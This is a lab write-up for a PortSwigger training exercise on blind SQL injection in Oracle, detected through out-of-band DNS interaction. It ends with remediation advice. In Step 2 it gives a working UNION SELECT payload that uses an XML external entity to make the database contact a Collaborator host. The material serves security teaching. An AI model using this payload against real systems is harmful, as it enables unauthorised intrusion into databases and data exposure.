# Lab: Blind SQL Injection with Out-of-Band Interaction

**Category:** SQL Injection
**Difficulty:** Practitioner
**Lab link:** [Blind SQL injection with out-of-band interaction](https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band)

## Overview

The `TrackingId` cookie is vulnerable to blind SQL injection on an Oracle database. No content or timing signal is available. The only signal is an out-of-band DNS/HTTP interaction — the payload causes the database server to make a DNS lookup to Burp Collaborator, confirming injection.

## Key Concepts

- **Out-of-band (OOB) interaction:** The database server makes an external network request (DNS or HTTP) to an attacker-controlled host. This is detectable even when the application response gives no feedback.
- **Oracle XXE-based DNS lookup:** Oracle's `EXTRACTVALUE(xmltype(...))` can trigger an HTTP/DNS request during XML parsing via an external entity reference.
- **Burp Collaborator:** A service that receives and logs DNS/HTTP callbacks, used to confirm OOB interaction.

## Attack Flow

### Step 1 — Generate a Collaborator payload

In Burp Suite Professional: **Burp** → **Burp Collaborator client** → **Copy to clipboard**.

### Step 2 — Inject to trigger DNS lookup

Append to `TrackingId`:
```
' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://COLLABORATOR-SUBDOMAIN/"> %remote;]>'),'/l') FROM dual--
```

### Step 3 — Confirm in Collaborator

Click **Poll now** in Burp Collaborator. A DNS interaction appears — lab solved.

## Note

This lab requires Burp Suite Professional with Burp Collaborator. It cannot be fully automated without access to the Collaborator API.

## Remediation

- Use parameterised queries.
- Restrict outbound network access from database servers at the firewall level.
- Disable unnecessary XML features in the database (e.g. Oracle's `UTL_HTTP`, `UTL_FILE`).
